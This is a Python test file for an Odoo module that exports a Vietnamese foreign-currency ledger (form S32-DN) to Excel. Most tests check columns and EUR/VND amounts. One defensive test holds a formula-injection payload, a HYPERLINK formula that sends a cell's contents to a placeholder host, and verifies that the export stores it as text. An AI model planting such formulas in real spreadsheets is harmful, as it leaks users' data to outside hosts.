# -*- coding: utf-8 -*-
# Target: Odoo 15.0 Community Edition
# Test conventions: unittest names (setUpClass), self-describing test
# names, and calls to the wizards' private helpers under test.
# pylint: disable=missing-class-docstring,missing-function-docstring
# pylint: disable=invalid-name,protected-access
"""Excel export of the foreign-currency ledger (S32-DN)."""

import base64
import io
import re
import zipfile
from xml.etree import ElementTree

from odoo.tests import TransactionCase, tagged

from odoo.addons.account.tests.common import AccountTestInvoicingCommon
from odoo.addons.l10n_vn_vas_reports.report.xlsx_writer import VnXlsxWriter

SHEET_NS = "{http://schemas.openxmlformats.org/spreadsheetml/2006/main}"

#: Columns A-E, 1-10 of the printed S32-DN form.
FORM_COLUMNS = ["A", "B", "C", "D", "E"] + [str(number) for number in range(1, 11)]


def _column_index(reference):
    """'A1' -> 0, 'AB7' -> 27."""
    index = 0
    for char in re.match(r"[A-Z]+", reference).group():
        index = index * 26 + ord(char) - ord("A") + 1
    return index - 1


def read_first_sheet(data):
    """-> the rows of the workbook's first sheet, as lists of cell texts.

    Read with the standard library: openpyxl is not installed with Odoo
    14.0-17.0, and xlsxwriter only writes.
    """
    with zipfile.ZipFile(io.BytesIO(data)) as book:
        strings = []
        if "xl/sharedStrings.xml" in book.namelist():
            table = ElementTree.fromstring(book.read("xl/sharedStrings.xml"))
            strings = [
                "".join(text.text or "" for text in item.iter(SHEET_NS + "t"))
                for item in table.iter(SHEET_NS + "si")
            ]
        sheet = ElementTree.fromstring(book.read("xl/worksheets/sheet1.xml"))

    rows = []
    for row in sheet.iter(SHEET_NS + "row"):
        cells = {}
        for cell in row.iter(SHEET_NS + "c"):
            value = cell.find(SHEET_NS + "v")
            if value is None:
                continue
            text = value.text
            if cell.get("t") == "s":
                text = strings[int(text)]
            cells[_column_index(cell.get("r"))] = text
        width = max(cells) + 1 if cells else 0
        rows.append([cells.get(index) for index in range(width)])
    return rows


@tagged("post_install", "-at_install")
class TestFxXlsx(AccountTestInvoicingCommon):

    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        # 1 EUR = 2 company units for the whole period.
        cls.eur = cls.env.ref("base.EUR")
        cls.eur.active = True
        cls.eur.rate_ids.unlink()
        cls.env["res.currency.rate"].create(
            {
                "name": "2026-01-01",
                "rate": 0.5,
                "currency_id": cls.eur.id,
                "company_id": cls.env.company.id,
            }
        )
        cls.invoice = cls.init_invoice(
            "out_invoice",
            amounts=[100.0],
            currency=cls.eur,
            invoice_date="2026-01-15",
            post=True,
        )

    def _export(self):
        wizard = self.env["vn.currency.ledger.wizard"].create(
            {
                "date_from": "2026-01-01",
                "date_to": "2026-03-31",
                "foreign_currency_id": self.eur.id,
            }
        )
        action = wizard.action_export_xlsx()
        self.assertEqual(action["type"], "ir.actions.act_url")
        self.assertTrue(wizard.xlsx_filename.endswith(".xlsx"))
        return read_first_sheet(base64.b64decode(wizard.xlsx_file))

    def test_wizard_offers_the_export(self):
        view = self.env.ref("l10n_vn_vas_reports.view_vn_currency_ledger_wizard_form")
        self.assertIn('name="action_export_xlsx"', view.arch)

    def test_sheet_has_the_form_column_letters(self):
        self.assertIn(FORM_COLUMNS, self._export())

    def test_currency_amount_and_its_vnd_value_share_a_row(self):
        rows = self._export()
        line = next(row for row in rows if self.invoice.name in row)
        debit = FORM_COLUMNS.index("3")  # Số phát sinh Nợ: ngoại tệ, then VNĐ
        self.assertEqual(float(line[debit]), self.invoice.amount_total)
        self.assertEqual(float(line[debit + 1]), self.invoice.amount_total_signed)
        self.assertEqual(float(line[FORM_COLUMNS.index("1")]), 2.0)


@tagged("post_install", "-at_install")
class TestXlsxText(TransactionCase):
    """Text from partners and documents is written as text, never run."""

    def test_text_starting_with_equals_is_not_a_formula(self):
        payload = '=HYPERLINK("https://example.invalid/?"&A1,"Xem")'
        data = VnXlsxWriter().build([{
            "name": "S",
            "columns": [("Diễn giải", 30, "text")],
            "rows": [("", [payload])],
        }])
        with zipfile.ZipFile(io.BytesIO(data)) as book:
            sheet = book.read("xl/worksheets/sheet1.xml").decode()
        self.assertNotIn("<f>", sheet)
        self.assertIn(payload, read_first_sheet(data)[-1])
